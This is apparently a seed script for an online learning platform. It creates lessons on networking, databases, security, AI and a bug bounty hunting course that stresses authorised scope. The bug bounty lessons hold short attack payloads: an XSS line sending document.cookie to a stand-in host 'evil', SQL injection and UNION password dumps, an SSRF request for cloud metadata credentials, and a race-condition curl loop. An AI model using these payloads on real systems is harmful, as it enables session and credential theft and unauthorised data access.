  addLesson({ moduleId: m2e.id, courseId: c2.id, title: "Metasploit Framework", type: "text", videoUrl: "", content: "## Metasploit Framework\n\nA popular penetration testing tool.\n\n### Basic Workflow\n1. `search` for an exploit.\n2. `use` the exploit.\n3. `set RHOSTS` (target IP).\n4. `set PAYLOAD` (what to run).\n5. `exploit`", duration: 45 });
  addLesson({ moduleId: m2e.id, courseId: c2.id, title: "Writing a Hacker's Report", type: "text", videoUrl: "", content: "## Writing a Hacker's Report\n\nEvery engagement ends with a report.\n\n### Structure\n1. **Executive Summary:** Non-technical overview for management.\n2. **Methodology:** What you did and how.\n3. **Findings:** List of vulnerabilities with CVSS scores and proof.\n4. **Recommendations:** How to fix each issue.", duration: 30 });

    } // end ethical hacking basics guard
    if (!existingTitles.includes("networking fundamentals")) {
  const c3 = createCourse({
    title: "Networking Fundamentals",
    categoryId: "cat-networking",
    description: "Understand IP addressing, routing, switches, and how data moves across networks. Build the foundation for any IT career.",
    coverImage: "", price: 3900, published: true, instructorId,
    level: "Beginner" as const, language: "English",
  });
  const m3a = createModule(c3.id, "Network Basics");
  addLesson({ moduleId: m3a.id, courseId: c3.id, title: "How Data Moves Across a Network", type: "text", videoUrl: "", content: "## The OSI Model\n\nA practical walk-through of how packets travel from your device to the internet.\n\n### 7 Layers\n7. **Application** — HTTP, FTP, DNS\n6. **Presentation** — Encryption, compression\n5. **Session** — Managing connections\n4. **Transport** — TCP/UDP\n3. **Network** — IP addressing, routing\n2. **Data Link** — MAC addresses, switches\n1. **Physical** — Cables, signals", duration: 30, preview: true });
  addLesson({ moduleId: m3a.id, courseId: c3.id, title: "IP Addressing Explained", type: "text", videoUrl: "", content: "## What is an IP Address?\n\n### IPv4\n- Format: `192.168.1.100`\n- 4 octets, 0-255 each\n\n### Private vs Public\n- **Private**: 192.168.x.x, 10.x.x.x, 172.16-31.x.x\n- **Public**: Everything else (routable on internet)\n\n### Subnet Masks\n- `/24` = 255.255.255.0 = 256 addresses\n- `/16` = 255.255.0.0 = 65,536 addresses", duration: 35 });
  const m3b = createModule(c3.id, "Routing & Switching");
  addLesson({ moduleId: m3b.id, courseId: c3.id, title: "Switches vs Routers", type: "text", videoUrl: "", content: "## Switches\n- Operate at **Layer 2** (Data Link)\n- Forward frames using **MAC addresses**\n- Connect devices within the same network\n\n## Routers\n- Operate at **Layer 3** (Network)\n- Forward packets using **IP addresses**\n- Connect **different networks** together", duration: 25 });
  addLesson({ moduleId: m3b.id, courseId: c3.id, title: "VLANs (Virtual LANs)", type: "text", videoUrl: "", content: "## VLANs\n\nDividing a single physical switch into multiple logical networks.\n\n### Why use VLANs?\n- **Security:** Isolate sensitive departments.\n- **Performance:** Reduce broadcast traffic.\n- **Organization:** Group by function, not location.", duration: 30 });
  const m3c = createModule(c3.id, "Subnetting & CIDR");
  addLesson({ moduleId: m3c.id, courseId: c3.id, title: "Subnetting Basics", type: "text", videoUrl: "", content: "## Subnetting\n\nSplitting a large network into smaller, manageable subnetworks.\n\n### Example: 192.168.1.0/24\n- Network: 192.168.1.0\n- Usable: 192.168.1.1 - 192.168.1.254\n- Broadcast: 192.168.1.255", duration: 40 });
  addLesson({ moduleId: m3c.id, courseId: c3.id, title: "VLSM (Variable Length Subnet Mask)", type: "text", videoUrl: "", content: "## VLSM\n\nUsing different subnet mask lengths for different subnets to save IP addresses.\n\n### Example:\n- Large subnet: `/22` (1024 IPs)\n- Medium subnet: `/24` (256 IPs)\n- Small subnet: `/28` (16 IPs)", duration: 35 });
  const m3d = createModule(c3.id, "Common Network Protocols");
  addLesson({ moduleId: m3d.id, courseId: c3.id, title: "TCP vs UDP", type: "text", videoUrl: "", content: "## TCP vs UDP\n\n- **TCP (Transmission Control Protocol):** Reliable, ordered, error-checked. Used for web browsing, email, file transfer.\n- **UDP (User Datagram Protocol):** Fast, connectionless, no guarantee. Used for streaming, VoIP, gaming.", duration: 25 });
  addLesson({ moduleId: m3d.id, courseId: c3.id, title: "DNS & DHCP", type: "text", videoUrl: "", content: "## DNS (Domain Name System)\nTranslates domain names to IP addresses.\n\n## DHCP (Dynamic Host Configuration Protocol)\nAutomatically assigns IP addresses to devices on a network.", duration: 30 });
  const m3e = createModule(c3.id, "Network Security Basics");
  addLesson({ moduleId: m3e.id, courseId: c3.id, title: "Firewalls & Packet Filtering", type: "text", videoUrl: "", content: "## Firewalls\n\nA firewall controls traffic between networks.\n\n### Types:\n- **Stateless:** Checks individual packets.\n- **Stateful:** Tracks connections.\n- **Next-Gen:** Inspects application-layer data.", duration: 35 });
  addLesson({ moduleId: m3e.id, courseId: c3.id, title: "Common Network Attacks", type: "text", videoUrl: "", content: "## Network Attacks\n\n- **DDoS:** Overwhelming a target with traffic.\n- **Man-in-the-Middle:** Intercepts communication.\n- **ARP Spoofing:** Associates attacker's MAC with victim's IP.\n- **Port Scanning:** Probing for open services.", duration: 30 });

    } // end networking fundamentals guard
    if (!existingTitles.includes("database administration starter")) {
  const c4 = createCourse({
    title: "Database Administration Starter",
    categoryId: "cat-database",
    description: "Introduction to relational databases, SQL, and daily DBA tasks you'll need on the job. Includes backup, recovery, and performance tuning basics.",
    coverImage: "", price: 5900, published: true, instructorId,
    level: "Intermediate" as const, language: "English",
  });
  const m4a = createModule(c4.id, "Database Fundamentals");
  addLesson({ moduleId: m4a.id, courseId: c4.id, title: "What is a Database?", type: "text", videoUrl: "", content: "## Databases everywhere\n\n### Types of Databases\n- **Relational** (SQL) — MySQL, PostgreSQL, Oracle\n- **NoSQL** — MongoDB, Redis, Cassandra\n\n### The DBA role\nA Database Administrator (DBA) ensures databases run efficiently and securely.", duration: 20, preview: true });
  addLesson({ moduleId: m4a.id, courseId: c4.id, title: "SQL Basics — SELECT, INSERT, UPDATE, DELETE", type: "text", videoUrl: "", content: "## The 4 basic SQL operations (CRUD)\n\n### Create — INSERT\n```sql\nINSERT INTO students (name, email)\nVALUES ('John Doe', 'john@example.com');\n```\n\n### Read — SELECT\n```sql\nSELECT * FROM students WHERE name = 'John Doe';\n```\n\n### Update — UPDATE\n```sql\nUPDATE students SET email = 'john.new@example.com' WHERE id = 1;\n```\n\n### Delete — DELETE\n```sql\nDELETE FROM students WHERE id = 1;\n```", duration: 40, preview: true });
  const m4b = createModule(c4.id, "DBA Daily Tasks");
  addLesson({ moduleId: m4b.id, courseId: c4.id, title: "Backup & Recovery", type: "text", videoUrl: "", content: "## The #1 DBA responsibility\n\n### Backup types\n1. **Full backup** — entire database\n2. **Incremental** — changes since last backup\n3. **Differential** — changes since last full backup\n\n### The 3-2-1 Rule\n- **3** copies of data\n- **2** different storage types\n- **1** offsite copy", duration: 35 });
  addLesson({ moduleId: m4b.id, courseId: c4.id, title: "User Management & Permissions", type: "text", videoUrl: "", content: "## Managing Access\n\n### Creating a user\n```sql\nCREATE USER 'app_user'@'localhost' IDENTIFIED BY 'StrongPass123!';\n\n### Granting permissions\n```sql\nGRANT SELECT, INSERT, UPDATE ON mydb.* TO 'app_user'@'localhost';\n\n### Principle of Least Privilege\nOnly grant the minimum permissions needed for the task.", duration: 30 });
  const m4c = createModule(c4.id, "SQL Advanced Techniques");
  addLesson({ moduleId: m4c.id, courseId: c4.id, title: "JOINs Explained", type: "text", videoUrl: "", content: "## JOINs\n\nCombining data from multiple tables.\n\n### INNER JOIN\nReturns matching rows in both tables.\n### LEFT JOIN\nReturns all rows from left table + matching from right.\n### RIGHT JOIN\nReturns all rows from right table + matching from left.\n### FULL OUTER JOIN\nReturns all rows when there's a match in either table.", duration: 45 });
  addLesson({ moduleId: m4c.id, courseId: c4.id, title: "Subqueries & CTEs", type: "text", videoUrl: "", content: "## Subqueries\n\nA query nested inside another query.\n\n### Common Table Expressions (CTEs)\nMake complex queries more readable.\n```sql\nWITH sales_summary AS (\n  SELECT product_id, SUM(amount) AS total\n  FROM sales GROUP BY product_id\n)\nSELECT * FROM sales_summary WHERE total > 1000;\n```", duration: 40 });
  const m4d = createModule(c4.id, "Database Security");
  addLesson({ moduleId: m4d.id, courseId: c4.id, title: "Protecting Against SQL Injection", type: "text", videoUrl: "", content: "## SQL Injection\n\nAttacker inserts malicious SQL into input fields.\n\n### Prevention:\n- Use **parameterized queries** / prepared statements.\n- Never concatenate user input into SQL strings.\n- Validate and sanitize all inputs.", duration: 35 });
  addLesson({ moduleId: m4d.id, courseId: c4.id, title: "Encrypting Data at Rest & in Transit", type: "text", videoUrl: "", content: "## Encryption\n\n- **At Rest:** TDE (Transparent Data Encryption) for files on disk.\n- **In Transit:** SSL/TLS for connections to the database.\n- **Application Level:** Encrypting sensitive fields (PII, passwords) before storing.", duration: 30 });
  const m4e = createModule(c4.id, "Performance Tuning Basics");
  addLesson({ moduleId: m4e.id, courseId: c4.id, title: "Indexes & Query Optimization", type: "text", videoUrl: "", content: "## Indexes\n\nSpeed up data retrieval at the cost of write performance.\n\n### B-Tree Index\nDefault for most data types.\n\n### EXPLAIN Plan\nAnalyze how the database executes a query to find bottlenecks.", duration: 40 });
  addLesson({ moduleId: m4e.id, courseId: c4.id, title: "Monitoring Database Health", type: "text", videoUrl: "", content: "## Monitoring\n\nTrack key metrics:\n- **CPU & Memory usage**\n- **Disk I/O**\n- **Slow query log**\n- **Connection count**\n- **Replication lag** (if using replicas)", duration: 30 });

    } // end database administration starter guard
    if (!existingTitles.includes("cyber security essentials")) {
  const c5 = createCourse({
    title: "Cyber Security Essentials",
    categoryId: "cat-cyber-security",
    description: "Learn the core principles of cyber security: threat types, defense strategies, and how to protect yourself and your organization from cyber attacks.",
    coverImage: "", price: 2500, published: true, instructorId,
    level: "Beginner" as const, language: "English",
  });
  const m5a = createModule(c5.id, "Security Fundamentals");
  addLesson({ moduleId: m5a.id, courseId: c5.id, title: "What is Cyber Security?", type: "text", videoUrl: "", content: "# What is Cyber Security?\n\nCyber security is the practice of protecting systems, networks, and data from digital attacks.\n\n## Key concepts\n- **Confidentiality** — keeping data private\n- **Integrity** — keeping data accurate and unaltered\n- **Availability** — keeping systems running when needed\n\nTogether these are known as the **CIA Triad**.", duration: 20, preview: true });
  addLesson({ moduleId: m5a.id, courseId: c5.id, title: "Common Cyber Threats", type: "text", videoUrl: "", content: "# Common Cyber Threats\n\n- **Phishing** — fraudulent emails tricking users\n- **Malware** — viruses, ransomware, spyware\n- **DDoS** — overwhelming systems with traffic\n- **Man-in-the-middle** — intercepting communications\n- **SQL Injection** — exploiting database queries\n\n### Defense in depth\nNever rely on a single security measure. Layer your defenses.", duration: 30, preview: true });
  const m5b = createModule(c5.id, "Network Defense");
  addLesson({ moduleId: m5b.id, courseId: c5.id, title: "Firewalls & IDS/IPS", type: "text", videoUrl: "", content: "## Firewalls\n\nFilter network traffic based on rules.\n\n### Types:\n- **Network Firewall:** Filters by IP/port.\n- **Application Firewall (WAF):** Inspects HTTP traffic.\n\n## IDS/IPS\n- **IDS (Intrusion Detection System):** Alerts on suspicious activity.\n- **IPS (Intrusion Prevention System):** Blocks suspicious activity automatically.", duration: 35 });
  addLesson({ moduleId: m5b.id, courseId: c5.id, title: "Encryption Fundamentals", type: "text", videoUrl: "", content: "## Encryption\n\nScrambling data so only authorized parties can read it.\n\n### Symmetric Encryption\n- Same key for encryption and decryption.\n- Fast, used for bulk data (AES).\n\n### Asymmetric Encryption\n- Public key (encrypts) + Private key (decrypts).\n- Used for secure key exchange (RSA, ECC).\n\n### Hashing\n- One-way function.\n- Used for password storage (bcrypt, SHA-256).", duration: 40 });
  const m5c = createModule(c5.id, "Endpoint & Identity Security");
  addLesson({ moduleId: m5c.id, courseId: c5.id, title: "Endpoint Protection", type: "text", videoUrl: "", content: "## Endpoint Security\n\nProtecting devices (laptops, phones, servers) that connect to the network.\n\n### Solutions:\n- **EDR (Endpoint Detection & Response):** Monitors for threats.\n- **DLP (Data Loss Prevention):** Stops data exfiltration.\n- **Antivirus/Antimalware:** Scans for known bad signatures.", duration: 30 });
  addLesson({ moduleId: m5c.id, courseId: c5.id, title: "Identity & Access Management (IAM)", type: "text", videoUrl: "", content: "## IAM\n\nManaging digital identities and access rights.\n\n### Concepts:\n- **Authentication:** Proving who you are (passwords, MFA).\n- **Authorization:** What you are allowed to do.\n- **MFA (Multi-Factor Authentication):** At least two of:\n  1. Something you know (password)\n  2. Something you have (phone)\n  3. Something you are (fingerprint)", duration: 35 });
  const m5d = createModule(c5.id, "Incident Response");
  addLesson({ moduleId: m5d.id, courseId: c5.id, title: "The Incident Response Lifecycle", type: "text", videoUrl: "", content: "## NIST IR Phases\n\n1. **Preparation:** Plans, tools, training.\n2. **Detection & Analysis:** Identify and scope the incident.\n3. **Containment, Eradication & Recovery:** Stop the bleed, clean up, restore.\n4. **Post-Incident Activity:** Lessons learned, improve processes.", duration: 30 });
  addLesson({ moduleId: m5d.id, courseId: c5.id, title: "Building a Security Culture", type: "text", videoUrl: "", content: "## Security starts with people\n\n### Essential policies\n- **Password policy** — minimum 12 characters\n- **Access control** — principle of least privilege\n- **Data classification** — public, internal, confidential, restricted\n- **Incident response plan**\n\n### Best practices\n- Enable Multi-Factor Authentication (MFA)\n- Keep all software updated\n- Train employees on phishing awareness\n- Backup data regularly\n- Encrypt sensitive data", duration: 35 });

    } // end cyber security essentials guard
    if (!existingTitles.includes("introduction to artificial intelligence")) {
  const c6 = createCourse({
    title: "Introduction to Artificial Intelligence",
    categoryId: "cat-ai",
    description: "Discover the world of AI — from machine learning and neural networks to real-world applications. Learn how AI is transforming industries and how you can get started building AI solutions.",
    coverImage: "", price: 4500, published: true, instructorId,
    level: "Beginner" as const, language: "English",
  });
  const m6a = createModule(c6.id, "Understanding AI");
  addLesson({ moduleId: m6a.id, courseId: c6.id, title: "What is Artificial Intelligence?", type: "text", videoUrl: "", content: "# What is Artificial Intelligence?\n\nAI is the ability of a computer system to perform tasks that typically require human intelligence.\n\n## Types of AI\n\n### 1. Narrow AI (ANI)\n- Siri, Alexa (voice assistants)\n- Spam filters\n- Recommendation systems\n- ChatGPT, Claude\n\n### 2. General AI (AGI)\nA machine with human-level intelligence across any task. Does not exist yet.\n\n### 3. Superintelligent AI (ASI)\nA machine that surpasses human intelligence. Purely theoretical.\n\n> **All AI today is Narrow AI.**", duration: 25, preview: true });
  addLesson({ moduleId: m6a.id, courseId: c6.id, title: "AI, Machine Learning & Deep Learning — What's the Difference?", type: "text", videoUrl: "", content: "# The AI Hierarchy\n\nAI ⊃ Machine Learning ⊃ Deep Learning\n\n## Machine Learning (ML)\nA subset of AI where machines learn patterns from data.\n\n### Three types:\n1. **Supervised Learning** — learn from labeled examples\n2. **Unsupervised Learning** — find patterns in unlabeled data\n3. **Reinforcement Learning** — learn by trial and error\n\n## Deep Learning (DL)\nA subset of ML using neural networks with many layers.\n\n### Powers:\n- Image recognition\n- Natural language processing (ChatGPT)\n- Speech recognition\n- Autonomous vehicles\n- Generative AI", duration: 30, preview: true });
  const m6b = createModule(c6.id, "How Machine Learning Works");
  addLesson({ moduleId: m6b.id, courseId: c6.id, title: "The Machine Learning Workflow", type: "text", videoUrl: "", content: "# The ML Workflow\n\n1. **Define the Problem** — What are you trying to predict?\n2. **Collect Data** — quality + quantity matter\n3. **Prepare Data** — clean, transform, split (80/20)\n4. **Choose a Model** — classification, regression, clustering\n5. **Train** — feed training data to the algorithm\n6. **Evaluate** — test on unseen data (accuracy, precision, recall)\n7. **Deploy & Monitor** — put into production\n\n> Models can degrade over time as real-world data changes (data drift).", duration: 40 });
  addLesson({ moduleId: m6b.id, courseId: c6.id, title: "Training, Testing & Overfitting", type: "text", videoUrl: "", content: "# Training vs Testing\n\n## The Golden Rule\n**Never test on your training data.**\n\n## Overfitting\nA model that memorizes training data but fails on new data.\n\n### Prevention:\n1. More data\n2. Simpler model\n3. Regularization\n4. Cross-validation\n5. Early stopping\n6. Dropout (deep learning)\n\n## Underfitting\nA model too simple to capture patterns.\n\n## The Sweet Spot 🎯\nA model that generalizes well — captures patterns without memorizing noise.", duration: 35 });
  const m6c = createModule(c6.id, "Data Preparation for ML");
  addLesson({ moduleId: m6c.id, courseId: c6.id, title: "Collecting & Cleaning Data", type: "text", videoUrl: "", content: "## Data Cleaning\n\nReal-world data is messy. Cleaning is 80% of the work.\n\n### Common issues:\n- **Missing values:** Impute or remove.\n- **Duplicates:** Identify and drop.\n- **Outliers:** Statistical anomalies that skew results.\n- **Inconsistent formatting:** Standardize dates, text casing, etc.", duration: 35 });
  addLesson({ moduleId: m6c.id, courseId: c6.id, title: "Feature Engineering", type: "text", videoUrl: "", content: "## Feature Engineering\n\nCreating meaningful inputs for your model.\n\n### Techniques:\n- **Encoding categorical variables:** One-hot encoding, label encoding.\n- **Scaling/Normalization:** Bringing numbers to a similar range (0-1).\n- **Feature extraction:** Getting embeddings from text/images.\n- **Feature selection:** Keeping only the most predictive columns.", duration: 40 });
  const m6d = createModule(c6.id, "Building Simple Models");
  addLesson({ moduleId: m6d.id, courseId: c6.id, title: "Linear & Logistic Regression", type: "text", videoUrl: "", content: "## Linear Regression\n\nPredicting a continuous number.\n*Example: House prices, temperature, sales.*\n\n## Logistic Regression\n\nPredicting a category (Yes/No, Spam/Not Spam).\n*Example: Will a customer churn? Is this email spam?*", duration: 35 });
  addLesson({ moduleId: m6d.id, courseId: c6.id, title: "Decision Trees & Random Forests", type: "text", videoUrl: "", content: "## Decision Trees\n\nMaking decisions by asking a series of Yes/No questions.\n\n### Random Forest\nCombines many decision trees for better accuracy and less overfitting.\n\n### Pros:\n- Easy to understand.\n- Handles non-linear data well.\n- Requires little data preprocessing.", duration: 30 });
  const m6e = createModule(c6.id, "AI Ethics & Future of AI");
  addLesson({ moduleId: m6e.id, courseId: c6.id, title: "Bias & Fairness in AI", type: "text", videoUrl: "", content: "## AI Bias\n\nIf your training data is biased, your model will be biased.\n\n### Sources:\n- **Historical bias:** Past discrimination reflected in data.\n- **Sampling bias:** Data not representative of the population.\n- **Labeling bias:** Human labels contain subjective opinions.\n\n### Solutions:\n- Diverse datasets.\n- Fairness-aware algorithms.\n- Regular audits and human oversight.", duration: 35 });
  addLesson({ moduleId: m6e.id, courseId: c6.id, title: "AI Regulation & Jobs of the Future", type: "text", videoUrl: "", content: "## AI Regulation\n\nGovernments are creating frameworks to govern AI use.\n\n### Key concerns:\n- Privacy\n- Copyright & intellectual property\n- Deepfakes & misinformation\n- Autonomous weapons\n\n### Jobs of the Future\nAI will automate some jobs but create new ones. Focus on skills AI cannot easily replicate: critical thinking, creativity, empathy, and complex problem-solving.", duration: 30 });

    } // end introduction to artificial intelligence guard

    // ── Bug Bounty Hunting course (also added to existing DBs) ──
    if (!existingTitles.includes("bug bounty hunting: find, report & get paid")) {
      console.log("[autoseed] Adding missing course: Bug Bounty Hunting");
      const cBB = createCourse({
        title: "Bug Bounty Hunting: Find, Report & Get Paid",
        categoryId: "cat-ethical-hacking",
        description: "Turn your hacking skills into income. Master the full bug bounty workflow — reconnaissance, finding high-impact vulnerabilities in web apps and APIs, writing reports that get accepted, and getting paid. Built for hunters who want real results on HackerOne, Bugcrowd, Intigriti and private programs.",
        coverImage: "", price: 7900, published: true, instructorId: instrId,
        level: "Advanced" as const, language: "English", slug: "bug-bounty-hunting",
      });

      // Prerequisite: Ethical Hacking Basics (if present)
      const hackingPre = getCourseBySlug("ethical-hacking-basics");
      if (hackingPre) {
        mutate((d) => {
          const c = d.courses.find((x) => x.id === cBB.id);
          if (c) c.prerequisiteCourseIds = [hackingPre.id];
        });
      }

      // ===== Module 1 — Foundations of Bug Bounty =====
      const mBB1 = createModule(cBB.id, "Foundations of Bug Bounty");
      addLesson({ moduleId: mBB1.id, courseId: cBB.id, title: "What Is Bug Bounty Hunting?", type: "text", videoUrl: "", content: "# What Is Bug Bounty Hunting?\n\nA **bug bounty** is a reward paid by an organisation for responsibly reporting a security vulnerability in its systems.\n\n## The Players\n- **Researcher (you)** — finds and reports the bug.\n- **Program owner** — the company (e.g. Google, Meta, banks, telcos).\n- **Platform** — HackerOne, Bugcrowd, Intigriti, YesWeHack — or a private/VDP program.\n- **Triage team** — validates, deduplicates and rates your report.\n\n## Why Companies Pay\n- Cheaper than a breach (one breach costs far more than any bounty).\n- Crowdsourced coverage, 24/7.\n- Compliance drivers (ISO 27001, PCI-DSS, regulators).\n\n## What You Can Earn\n- Beginner: swag, hall-of-fame, $0-$500.\n- Intermediate: $500-$3,000 per valid bug.\n- Top hunters: $10k-$100k+ for a critical (RCE, cloud takeover).\n\n> **Reality check:** your first bug is the hardest. Methodology and persistence beat shiny tools.", duration: 25, preview: true });
      addLesson({ moduleId: mBB1.id, courseId: cBB.id, title: "Rules of Engagement, Scope & Safe Harbor", type: "text", videoUrl: "", content: "# The Rules Come First\n\nBreaking the rules can land you in prison - even with good intentions.\n\n## Scope\nEvery program publishes **in-scope** assets (domains, apps, IP ranges) and **out-of-scope** ones (third-party sites, marketing pages, DoS). Stay inside scope - always.\n\n## Safe Harbor\nA legal clause promising the vendor will not pursue action if you follow their policy. Read it - but it is not blanket immunity from the law.\n\n## Golden Rules\n1. **Authorisation is everything** - no written scope = no testing.\n2. **Never** access, modify or exfiltrate real user data. Use your own accounts.\n3. **No DoS** - do not hammer production.\n4. **No social engineering** unless explicitly allowed.\n5. **Report promptly** and keep it confidential until fixed.\n\n## The Law\n- US CFAA - UK Computer Misuse Act - Ethiopia Computer Crime Proclamation 958/2016 - EU GDPR.\n\n> A 'good' hack outside scope is still a crime.", duration: 30, preview: true });
      addLesson({ moduleId: mBB1.id, courseId: cBB.id, title: "How Payouts, Severity & Duplicates Work", type: "text", videoUrl: "", content: "# Severity to Reward\n\nBounties are usually priced by **severity**, often using **CVSS**.\n\n## CVSS in one line\nA score 0-10 built from: Attack Vector, Complexity, Privileges, User Interaction and the CIA impact (Confidentiality, Integrity, Availability).\n\n| Severity | CVSS | Typical bounty |\n|---|---|---|\n| Critical | 9.0-10 | $3k-$50k+ |\n| High | 7.0-8.9 | $1k-$10k |\n| Medium | 4.0-6.9 | $200-$1k |\n| Low | 0.1-3.9 | $0-$200 / swag |\n\n## The three things that decide your payday\n1. **Impact** - what can an attacker actually do?\n2. **Validity** - is it reproducible and in scope?\n3. **Uniqueness** - are you the first to report it?\n\n## Duplicates\nIf someone reported the same root cause first, yours is a duplicate and may pay nothing. Speed and recon quality matter.\n\n> **Pro tip:** a well-written Medium gets triaged faster than a vague Critical claim.", duration: 35 });

      // ===== Module 2 — Reconnaissance =====
      const mBB2 = createModule(cBB.id, "Reconnaissance: Mapping the Attack Surface");
      addLesson({ moduleId: mBB2.id, courseId: cBB.id, title: "Passive Recon: OSINT & Subdomain Enumeration", type: "text", videoUrl: "", content: "# Passive Recon (No Packets to the Target)\n\n## Goal\nBuild the biggest possible map of the attack surface without touching the target.\n\n## Subdomain enumeration\n```bash\nsubfinder -d target.com -all -o subs.txt\namass enum -passive -d target.com\ncurl -s https://crt.sh/?q=%25.target.com | jq -r '.[].name_value' | sort -u\n```\nCertificate Transparency (crt.sh) is gold - every TLS cert reveals hostnames.\n\n## Google Dorks\n```\nsite:target.com -www\nsite:target.com inurl:api\nsite:target.com ext:env OR ext:bak OR ext:old\n```\n\n## Other Goldmines\n- **Shodan / Censys** - exposed services by IP / org.\n- **GitHub** - leaked secrets: `org:target api_key`, plus trufflehog scans.\n- **Wayback Machine** - old endpoints that may still be alive.\n- **theHarvester** - emails, hosts, employee names.\n\n> Passive recon is quiet and legal - it never touches the target's servers.", duration: 40 });
      addLesson({ moduleId: mBB2.id, courseId: cBB.id, title: "Active Recon: Probing, Fingerprinting & Content Discovery", type: "text", videoUrl: "", content: "# Active Recon (You Now Talk to the Target - Stay in Scope!)\n\n## Resolve & probe\n```bash\ndnsx -l subs.txt -a -resp\nhttpx -l subs.txt -sc -title -tech-detect -o live.txt\n```\n\n## Ports & services\n```bash\nnmap -sV -sC -iL live_ips.txt -oA scan\nnaabu -l subs.txt -top-ports 1000\n```\n\n## Content discovery\n```bash\nffuf -u https://target.com/FUZZ -w seclists/Discovery/Web-Content/raft-medium-directories.txt\nkatana -u https://target.com -jc   # crawl + JS endpoints\ngau target.com | sort -u            # known URLs from archives\n```\n\n## What You Are Looking For\n- New / forgotten hosts (`dev-`, `staging-`, `admin-`).\n- Outdated frameworks with known CVEs.\n- Open APIs, Swagger / `/api-docs`, JWTs.\n- Exposed `.git`, `.env`, backup files.\n\n> The hunter who finds `staging-admin.target.com` usually finds the bug.", duration: 45 });
      addLesson({ moduleId: mBB2.id, courseId: cBB.id, title: "Managing Your Attack Surface", type: "text", videoUrl: "", content: "# Turn Recon into a Plan\n\n## De-duplicate & prioritise\nSort assets by **likelihood of bugs**:\n1. Auth / login flows\n2. Admin panels & internal tools\n3. APIs & GraphQL\n4. Upload / file handling\n5. Payment & redemption logic\n\n## Keep notes\nFor every host record: tech stack, interesting params, auth needed?, screenshots.\n\n## Automate the boring parts\n- Recurring scans on a schedule (new subdomains appear daily).\n- **Nuclei** templates for known CVEs and misconfigurations:\n```bash\nnuclei -l live.txt -severity critical,high\n```\n\n## Do not spray and pray\nAutomation finds the easy 10%. Reading HTTP responses carefully finds the paid 90%.\n\n> **Bounty tip:** subscribe to new programs (first-mover advantage) and re-check old ones monthly.", duration: 30 });
      const labBB = addLesson({ moduleId: mBB2.id, courseId: cBB.id, title: "Lab: Subdomain & Port Enumeration", type: "lab", videoUrl: "", content: "## Hands-on Lab\n\nBuild the attack surface of a (fictional, in-scope) target `acme-corp.test`.\n\nFollow the steps in the lab pane. You will enumerate subdomains, resolve them, and discover open services.", duration: 45 });
      createLabConfig({
        lessonId: labBB.id, courseId: cBB.id,
        title: "Recon Lab: ACME Corp",
        description: "Enumerate subdomains and services for acme-corp.test, then identify the most promising target.",
        type: "cli_challenge", environment: "kali-sandbox", timeLimit: 45,
        steps: [
          { instruction: "Enumerate subdomains of acme-corp.test", expectedCommand: "subfinder -d acme-corp.test", hint: "Use subfinder with -d" },
          { instruction: "Resolve live hosts and detect tech", expectedCommand: "httpx -l subs.txt -sc -title -tech-detect", hint: "Pipe subs.txt into httpx" },
          { instruction: "Scan top ports of the discovered staging host", expectedCommand: "nmap -sV staging-admin.acme-corp.test", hint: "nmap -sV <host>" },
        ],
        commands: [
          { command: "subfinder -d acme-corp.test", output: "admin.acme-corp.test\napi.acme-corp.test\nstaging-admin.acme-corp.test\ndev.acme-corp.test", success: true },
          { command: "httpx -l subs.txt -sc -title -tech-detect", output: "https://api.acme-corp.test [200] [Swagger UI]\nhttps://staging-admin.acme-corp.test [200] [Admin Login]", success: true },
          { command: "nmap -sV staging-admin.acme-corp.test", output: "80/tcp  open  http\n443/tcp open  https\n8080/tcp open  http-proxy", success: true },
        ],
      });

      // ===== Module 3 — Web Vulnerability Hunting =====
      const mBB3 = createModule(cBB.id, "Hunting Web Vulnerabilities");
      addLesson({ moduleId: mBB3.id, courseId: cBB.id, title: "Broken Access Control & IDOR", type: "text", videoUrl: "", content: "# Broken Access Control - OWASP #1\n\n## IDOR (Insecure Direct Object Reference)\nOccurs when an object is accessed purely by its identifier with no ownership check.\n\n```\nGET /api/orders/1001   -> your order\nGET /api/orders/1002   -> someone else's order!\n```\n\n## Where to Look\n- Sequential / predictable IDs (numeric, UUIDv1, timestamps).\n- `user_id`, `account_id`, `tenant_id` in JSON bodies or query strings.\n- GraphQL: swap IDs in `node(id:)`.\n\n## Horizontal vs Vertical\n- **Horizontal** - same privilege, different user (user A reads user B).\n- **Vertical** - lower privilege reaches higher (user reaches an admin function).\n\n## Techniques\n1. Create two accounts; capture requests for both.\n2. Replay request A with B's token and vice-versa.\n3. Change IDs and methods (`GET` to `PUT`/`DELETE`), or wrap in arrays `[1002]`.\n4. Try headers like `X-Original-URL`, `X-Forwarded-For: 127.0.0.1`.\n\n> Access control bugs pay well because the impact is obvious: **other people's data**.", duration: 40 });
      addLesson({ moduleId: mBB3.id, courseId: cBB.id, title: "Injection: XSS, SQLi, SSRF & SSTI", type: "text", videoUrl: "", content: "# Injection Families\n\n## XSS (Cross-Site Scripting)\nInjecting JavaScript that runs in a victim's browser.\n- **Reflected** - in a response to your own request.\n- **Stored** - persisted (comments, profiles) - higher impact.\n- **DOM** - client-side sinks (`innerHTML`, `eval`).\n```html\n\"><img src=x onerror=fetch('//evil/'+document.cookie)>\n```\nFocus on **stored XSS in admin views** - that is what pays.\n\n## SQL Injection\n```sql\n' OR 1=1-- \n' UNION SELECT username,password FROM users-- \n```\nUse **sqlmap** for confirmation, but a manual PoC is cleaner.\n\n## SSRF (Server-Side Request Forgery)\nMake the server fetch a URL you control.\n```\nPOST /fetch  {\"url\":\"http://169.254.169.254/latest/meta-data/iam/security-credentials/\"}\n```\nCloud metadata access is often **Critical**.\n\n## SSTI (Server-Side Template Injection)\n```\n{{7*7}}   -> 49   (Jinja2 / Twig)\n{{config}}\n```\nCan escalate to RCE.\n\n> Always prove impact with the **least destructive** payload possible.", duration: 45 });
      addLesson({ moduleId: mBB3.id, courseId: cBB.id, title: "Business Logic & Race Conditions", type: "text", videoUrl: "", content: "# Logic Bugs - the Hunter's Edge\n\nScanners cannot find these. You can.\n\n## Common logic flaws\n- **Negative quantities / prices** in a cart (`qty=-1`, `price=0`).\n- **Coupon/discount abuse** - reuse, stack, or apply to others.\n- **Workflow skipping** - jump straight to step 3 of a checkout.\n- **Unlimited free trials** - reset via field manipulation.\n- **Privilege via mass-assignment** - add `\"role\":\"admin\"` to a profile update.\n\n## Race Conditions\nMultiple requests processed at once bypass limits (e.g. redeem a gift card twice):\n```bash\nseq 1 20 | xargs -P20 -I{} curl -s -X POST https://target/redeem -d 'code=GIFT50'\n```\nUse **Burp Turbo Intruder** or **race-the-web** to fire parallel requests.\n\n> Logic bugs are high-value **and** low-duplicate - fewer hunters look for them.", duration: 40 });
